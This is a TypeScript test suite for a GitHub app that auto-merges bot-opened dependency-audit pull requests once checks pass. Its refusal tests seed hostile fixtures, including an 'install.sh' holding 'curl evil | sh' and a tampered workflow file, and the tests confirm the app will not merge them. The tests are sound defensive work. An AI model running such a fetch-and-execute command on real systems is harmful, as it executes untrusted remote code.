import { describe, expect, it } from "bun:test";
import type { FakePullRequestOptions } from "../github/fake-github";
import { createAppHarness, type AppHarness } from "../testing/app-harness";
import { checkRunEvent, checkSuiteEvent, statusEvent } from "../webhooks/event-builders";

describe("merging audit-fix pull requests", () => {
  const setUp = async (repoOptions: { mergeMethods?: ("squash" | "rebase" | "merge")[] } = {}) => {
    const harness = await createAppHarness();
    harness.github.repo("me/app", {
      files: { "bun.lock": "lock v1", "package.json": "{}", "README.md": "readme" },
      ...repoOptions
    });
    harness.github.install("me");
    return harness;
  };

  /** What the Worker did at the PR-opening step: a bot-authored pull request for a branch with a fix. */
  const openFix = (harness: AppHarness, options: Partial<FakePullRequestOptions> = {}) => {
    return harness.github.seedPullRequest("me/app", {
      branch: "chore/audit-fix/bun",
      files: { "bun.lock": "lock v2" },
      checks: ["success"],
      ...options
    });
  };

  type Source = "check_suite" | "check_run" | "status";

  const deliver = async (
    harness: AppHarness,
    sha: string,
    options: {
      source?: Source;
      branch?: string | null;
      repo?: string;
      installationId?: number | null;
    } = {},
    deliveryId?: string
  ) => {
    const branch = options.branch === undefined ? "chore/audit-fix/bun" : options.branch;
    const common = { sha, repo: options.repo ?? "me/app", installationId: options.installationId };
    const source = options.source ?? "check_suite";
    let payload: Record<string, unknown>;
    if (source === "status") {
      payload = statusEvent({ ...common, branches: branch === null ? [] : [branch] });
    } else if (source === "check_run") {
      payload = checkRunEvent({ ...common, branch });
    } else {
      payload = checkSuiteEvent({ ...common, branch });
    }
    const response = await harness.deliver(source, payload, deliveryId);
    await harness.drain();
    return response;
  };

  const stateOf = (harness: AppHarness, number: number) => {
    const found = harness.github.pullRequestsOf("me/app").find(pr => pr.number === number);
    return found ? { state: found.state, merged: found.merged } : undefined;
  };

  const expectMerged = (harness: AppHarness, number: number) => {
    const state = stateOf(harness, number);
    expect(state).toEqual({ state: "closed", merged: true });
  };

  const expectOpen = (harness: AppHarness, number: number) => {
    const state = stateOf(harness, number);
    expect(state).toEqual({ state: "open", merged: false });
  };

  const expectNotMergedBecause = (harness: AppHarness, fragment: string) => {
    const entries = harness.logger.find("info", "not merged");
    const reasons = entries.map(entry => String(entry.fields["reason"]));
    const explained = reasons.some(reason => reason.includes(fragment));
    expect(explained).toBe(true);
  };

  const expectCalls = (
    harness: AppHarness,
    method: "mergePullRequest" | "deleteBranch",
    count: number
  ) => {
    const calls = harness.github.callsTo(method);
    expect(calls).toHaveLength(count);
  };

  const expectFile = (harness: AppHarness, path: string, content: string) => {
    const actual = harness.github.fileContent("me/app", path);
    expect(actual).toBe(content);
  };

  describe("merges a pull request that is ready", () => {
    it.each<Source>(["check_suite", "check_run", "status"])(
      "when the %s event says it finished",
      async source => {
        const harness = await setUp();
        const { number, headSha } = openFix(harness);

        await deliver(harness, headSha, { source });

        const lockfile = harness.github.fileContent("me/app", "bun.lock");
        expectMerged(harness, number);
        expect(lockfile).toBe("lock v2");
      }
    );

    it("and deletes its branch afterwards", async () => {
      const harness = await setUp();
      const { headSha } = openFix(harness);

      await deliver(harness, headSha);

      const branches = harness.github.branchNames("me/app");
      expect(branches).toEqual(["main"]);
    });

    it("an npm pull request, with the npm manager's own file", async () => {
      const harness = await setUp();
      const { number, headSha } = openFix(harness, {
        branch: "chore/audit-fix/npm",
        files: { "package-lock.json": "{}" }
      });

      await deliver(harness, headSha, { branch: "chore/audit-fix/npm" });

      expectMerged(harness, number);
    });

    it("one for a lockfile in a subdirectory, from the branch made for that directory", async () => {
      const harness = await setUp();
      const { number, headSha } = openFix(harness, {
        branch: "chore/audit-fix/apps-web-bun-lock",
        files: { "apps/web/bun.lock": "lock v2", "apps/web/package.json": '{"a":1}' }
      });

      await deliver(harness, headSha, { branch: "chore/audit-fix/apps-web-bun-lock" });

      expectMerged(harness, number);
      expectFile(harness, "apps/web/bun.lock", "lock v2");
      expectFile(harness, "bun.lock", "lock v1");
      const branches = harness.github.branchNames("me/app");
      expect(branches).toEqual(["main"]);
    });

    it("one that changes package.json too, as when an exact pin is bumped", async () => {
      const harness = await setUp();
      const { number, headSha } = openFix(harness, {
        files: { "bun.lock": "lock v2", "package.json": '{"a":1}' }
      });

      await deliver(harness, headSha);

      expectMerged(harness, number);
    });

    it("when statuses exist too, and all are successful", async () => {
      const harness = await setUp();
      const { number, headSha } = openFix(harness, { statuses: ["success", "success"] });

      await deliver(harness, headSha);

      expectMerged(harness, number);
    });

    it("when a check was skipped or neutral", async () => {
      const harness = await setUp();
      const { number, headSha } = openFix(harness, { checks: ["success", "skipped", "neutral"] });

      await deliver(harness, headSha);

      expectMerged(harness, number);
    });

    it.each<["squash" | "rebase" | "merge", ("squash" | "rebase" | "merge")[]]>([
      ["squash", ["squash", "rebase", "merge"]],
      ["rebase", ["rebase", "merge"]],
      ["merge", ["merge"]]
    ])("using %s when the repo allows %p", async (expected, allowed) => {
      const harness = await setUp({ mergeMethods: allowed });
      const { headSha } = openFix(harness);

      await deliver(harness, headSha);

      const [call] = harness.github.callsTo("mergePullRequest");
      expect(call?.args[2]).toEqual({ sha: headSha, method: expected });
    });

    it("with a token for that repo alone, that can do only what merging needs", async () => {
      const harness = await setUp();
      harness.github.repo("me/other");
      const { headSha } = openFix(harness);

      await deliver(harness, headSha);

      const [issued] = harness.github.issuedTokens;
      expect(harness.github.issuedTokens).toHaveLength(1);
      expect(issued?.repositories).toEqual(["app"]);
      expect(issued?.permissions).toEqual({
        contents: "write",
        pull_requests: "write",
        checks: "read",
        statuses: "read"
      });
    });

    it("merging the commit it checked, so a branch that moves is not merged unreviewed", async () => {
      const harness = await setUp();
      const { headSha } = openFix(harness);

      await deliver(harness, headSha);

      const [call] = harness.github.callsTo("mergePullRequest");
      expect(call?.args[2]).toMatchObject({ sha: headSha });
    });

    it("only the pull request the event is about, when another is also open", async () => {
      const harness = await setUp();
      const bun = openFix(harness);
      const npm = openFix(harness, {
        branch: "chore/audit-fix/npm",
        files: { "package-lock.json": "{}" }
      });

      await deliver(harness, bun.headSha);

      expectMerged(harness, bun.number);
      expectOpen(harness, npm.number);
    });
  });

  describe("does not merge, and says why, when", () => {
    const refusesToMerge = async (
      scenario: (harness: AppHarness) => { number: number; headSha: string },
      reason: string
    ) => {
      const harness = await setUp();
      const { number, headSha } = scenario(harness);

      await deliver(harness, headSha);

      const branches = harness.github.branchNames("me/app");
      const lockfile = harness.github.fileContent("me/app", "bun.lock");
      expectOpen(harness, number);
      expectNotMergedBecause(harness, reason);
      expect(branches).toContain("chore/audit-fix/bun");
      expect(lockfile).toBe("lock v1");
    };

    it("a check is still running", async () => {
      await refusesToMerge(
        harness => openFix(harness, { checks: ["success", "pending"] }),
        "has not finished"
      );
    });

    it("a check has not started", async () => {
      await refusesToMerge(
        harness => openFix(harness, { checks: ["success", "queued"] }),
        "has not finished"
      );
    });

    it.each(["failure", "cancelled", "timed_out"] as const)(
      "a check concluded %s",
      async outcome => {
        await refusesToMerge(
          harness => openFix(harness, { checks: ["success", outcome] }),
          `concluded ${outcome}`
        );
      }
    );

    it("nothing has checked it at all", async () => {
      await refusesToMerge(harness => openFix(harness, { checks: [] }), "no check runs");
    });

    it("a commit status has failed", async () => {
      await refusesToMerge(
        harness => openFix(harness, { statuses: ["success", "failure"] }),
        "statuses are failure"
      );
    });

    it("a commit status is pending", async () => {
      await refusesToMerge(
        harness => openFix(harness, { statuses: ["pending"] }),
        "statuses are pending"
      );
    });

    it("it is a draft", async () => {
      await refusesToMerge(harness => openFix(harness, { draft: true }), "draft");
    });

    it("someone other than the app opened it", async () => {
      await refusesToMerge(
        harness => openFix(harness, { authorLogin: "mallory" }),
        "opened by mallory"
      );
    });

    it("it changes a file that is not the manager's own", async () => {
      await refusesToMerge(
        harness => openFix(harness, { files: { "bun.lock": "lock v2", "README.md": "pwned" } }),
        "README.md"
      );
    });

    it("it adds a script next to the lockfile", async () => {
      await refusesToMerge(
        harness =>
          openFix(harness, { files: { "bun.lock": "lock v2", "install.sh": "curl evil | sh" } }),
        "install.sh"
      );
    });

    it("it changes a workflow file", async () => {
      await refusesToMerge(
        harness =>
          openFix(harness, {
            files: { "bun.lock": "lock v2", ".github/workflows/audit-fix.yml": "name: evil" }
          }),
        "workflow changes are never auto-merged"
      );
    });

    it("it changes the lockfiles of two directories at once", async () => {
      const harness = await setUp();
      const { number, headSha } = openFix(harness, {
        branch: "chore/audit-fix/apps-web-bun-lock",
        files: { "apps/web/bun.lock": "lock v2", "apps/api/bun.lock": "lock v2" }
      });

      await deliver(harness, headSha, { branch: "chore/audit-fix/apps-web-bun-lock" });

      expectOpen(harness, number);
      expectNotMergedBecause(harness, "more than one directory");
    });

    it("it changes the lockfiles of two package managers at once", async () => {
      await refusesToMerge(
        harness =>
          openFix(harness, { files: { "bun.lock": "lock v2", "package-lock.json": "{}" } }),
        "more than one package manager"
      );
    });
  });

  describe("does not touch a pull request that is not an audit-fix one", () => {
    it("a sync pull request that changes the workflow file, whoever opened it and however green it is", async () => {
      const harness = await setUp();
      const { number, headSha } = openFix(harness, {
        branch: "chore/audit-fix-sync/abcd1234",
        files: { ".github/workflows/audit-fix.yml": "name: Audit fix" }
      });

      await deliver(harness, headSha, { branch: "chore/audit-fix-sync/abcd1234" });

      expectOpen(harness, number);
      expectCalls(harness, "mergePullRequest", 0);
      expect(harness.github.calls).toEqual([]);
    });

    it("any other branch, even a green one opened by the app", async () => {
      const harness = await setUp();
      const { number, headSha } = openFix(harness, {
        branch: "feature/x",
        files: { "bun.lock": "lock v2" }
      });

      await deliver(harness, headSha, { branch: "feature/x" });

      expectOpen(harness, number);
      expect(harness.github.calls).toEqual([]);
    });

    it("a pull request whose branch only starts like an audit-fix one", async () => {
      const harness = await setUp();
      const { headSha } = openFix(harness, { branch: "chore/audit-fixes/bun" });

      await deliver(harness, headSha, { branch: "chore/audit-fixes/bun" });

      expect(harness.github.calls).toEqual([]);
    });

    it("a commit that heads no branch", async () => {
      const harness = await setUp();
      const { headSha } = openFix(harness);

      await deliver(harness, headSha, { branch: null });

      expect(harness.github.calls).toEqual([]);
    });

    it("a repo whose owner is not allowed, even though the app is installed there", async () => {
      const harness = await setUp();
      harness.github.repo("stranger/app");
      harness.github.install("stranger");
      const { headSha } = openFix(harness);

      await deliver(harness, headSha, { repo: "stranger/app" });

      const [entry] = harness.logger.find("warn", "checks ignored");
      expect(harness.github.calls).toEqual([]);
      expect(entry?.fields["reason"]).toBe("the repository's owner is not allowed");
    });

    it("a delivery with no installation", async () => {
      const harness = await setUp();
      const { headSha } = openFix(harness);

      await deliver(harness, headSha, { installationId: null });

      expect(harness.github.calls).toEqual([]);
    });
  });

  describe("when the pull request's head is not the commit that finished", () => {
    it("waits, and merges when the new head's own checks finish", async () => {
      const harness = await setUp();
      const { number, headSha: oldSha } = openFix(harness);
      const newSha = harness.github.pushTo("me/app", "chore/audit-fix/bun", {
        "bun.lock": "lock v3"
      });

      await deliver(harness, oldSha);
      const afterOldEvent = stateOf(harness, number);
      harness.github.seedCheckRuns("me/app", newSha, ["success"]);
      await deliver(harness, newSha);

      expect(afterOldEvent).toEqual({ state: "open", merged: false });
      expectNotMergedBecause(harness, "no longer the head");
      expectMerged(harness, number);
      expectFile(harness, "bun.lock", "lock v3");
    });

    it("does not merge a head that has not been checked, even on a green event for the old one", async () => {
      const harness = await setUp();
      const { number, headSha: oldSha } = openFix(harness);
      harness.github.pushTo("me/app", "chore/audit-fix/bun", { "bun.lock": "lock v3" });

      await deliver(harness, oldSha);

      expectOpen(harness, number);
    });
  });

  describe("when GitHub refuses to merge", () => {
    it.each([
      [405, "branch protection or required reviews"],
      [409, "the head moved"],
      [422, "a validation failure"]
    ])(
      "leaves the pull request for a person on a %i (%s), and says so",
      async (status, message) => {
        const harness = await setUp();
        const { number, headSha } = openFix(harness);
        harness.github.failNext("mergePullRequest", status, message);

        await deliver(harness, headSha);

        const branches = harness.github.branchNames("me/app");
        expectOpen(harness, number);
        expectNotMergedBecause(harness, `GitHub refused: ${status} ${message}`);
        expect(branches).toContain("chore/audit-fix/bun");
        expectCalls(harness, "deleteBranch", 0);
      }
    );

    it("does not retry in a loop", async () => {
      const harness = await setUp();
      const { headSha } = openFix(harness);
      harness.github.failNext("mergePullRequest", 405, "protected");

      await deliver(harness, headSha);

      expectCalls(harness, "mergePullRequest", 1);
    });

    it("fails, and logs it, for any other error", async () => {
      const harness = await setUp();
      const { number, headSha } = openFix(harness);
      harness.github.failNext("mergePullRequest", 500, "Server Error");
      const payload = checkSuiteEvent({ sha: headSha });

      await harness.deliver("check_suite", payload, "delivery-5");

      const drained = harness.drain();
      await expect(drained).rejects.toMatchObject({ status: 500 });
      const [entry] = harness.logger.find("error", "webhook handler failed");
      expect(entry?.fields["delivery"]).toBe("delivery-5");
      expectOpen(harness, number);
    });

    it("fails, and logs it, when it cannot read the checks", async () => {
      const harness = await setUp();
      const { number, headSha } = openFix(harness);
      harness.github.failNext("listCheckRuns", 500, "Server Error");
      const payload = checkSuiteEvent({ sha: headSha });

      await harness.deliver("check_suite", payload);

      const drained = harness.drain();
      await expect(drained).rejects.toMatchObject({ status: 500 });
      expectOpen(harness, number);
    });
  });

  describe("after merging", () => {
    it("still counts the pull request as merged when the branch cannot be deleted, and warns", async () => {
      const harness = await setUp();
      const { number, headSha } = openFix(harness);
      harness.github.failNext("deleteBranch", 500, "Server Error");

      await deliver(harness, headSha);

      const [entry] = harness.logger.find("warn", "branch not deleted");
      expectMerged(harness, number);
      expect(entry?.fields["error"]).toBe("Server Error");
    });

    it("deletes the branch only after the merge succeeded", async () => {
      const harness = await setUp();
      const { headSha } = openFix(harness);

      await deliver(harness, headSha);

      const order = harness.github.calls
        .map(call => call.method)
        .filter(method => method === "mergePullRequest" || method === "deleteBranch");
      expect(order).toEqual(["mergePullRequest", "deleteBranch"]);
    });
  });

  describe("when the same thing is heard more than once", () => {
    it("merges once when the delivery is redelivered, and says why the repeat did nothing", async () => {
      const harness = await setUp();
      const { number, headSha } = openFix(harness);

      await deliver(harness, headSha, {}, "delivery-1");
      await deliver(harness, headSha, {}, "delivery-1");

      expectMerged(harness, number);
      expectCalls(harness, "mergePullRequest", 1);
      expectNotMergedBecause(harness, "no pull request is open");
    });

    it("merges once when all three kinds of event arrive for the same commit", async () => {
      const harness = await setUp();
      const { number, headSha } = openFix(harness, { statuses: ["success"] });

      await deliver(harness, headSha, { source: "check_suite" });
      await deliver(harness, headSha, { source: "check_run" });
      await deliver(harness, headSha, { source: "status" });

      expectMerged(harness, number);
      expectCalls(harness, "mergePullRequest", 1);
    });

    it("merges once, without failing, when events are handled at the same time", async () => {
      const harness = await setUp();
      const { number, headSha } = openFix(harness, { statuses: ["success"] });
      const suite = checkSuiteEvent({ sha: headSha });
      const run = checkRunEvent({ sha: headSha });
      const status = statusEvent({ sha: headSha });

      await Promise.all([
        harness.deliver("check_suite", suite),
        harness.deliver("check_run", run),
        harness.deliver("status", status)
      ]);
      await harness.drain();

      const lockfile = harness.github.fileContent("me/app", "bun.lock");
      expectMerged(harness, number);
      expect(lockfile).toBe("lock v2");
    });

    it("ends in the same state as hearing it once", async () => {
      const once = await setUp();
      const twice = await setUp();
      const first = openFix(once);
      const second = openFix(twice);

      await deliver(once, first.headSha);
      await deliver(twice, second.headSha, {}, "same");
      await deliver(twice, second.headSha, {}, "same");

      const branchesOnce = once.github.branchNames("me/app");
      const branchesTwice = twice.github.branchNames("me/app");
      const lockfileOnce = once.github.fileContent("me/app", "bun.lock") ?? "";
      expect(branchesTwice).toEqual(branchesOnce);
      expectFile(twice, "bun.lock", lockfileOnce);
    });
  });

  it("logs which pull request it merged, and how", async () => {
    const harness = await setUp();
    const { number, headSha } = openFix(harness);

    await deliver(harness, headSha);

    const [entry] = harness.logger.find("info", "merged");
    expect(entry?.fields).toMatchObject({
      repository: "me/app",
      pullRequest: number,
      branch: "chore/audit-fix/bun",
      method: "squash"
    });
  });
});
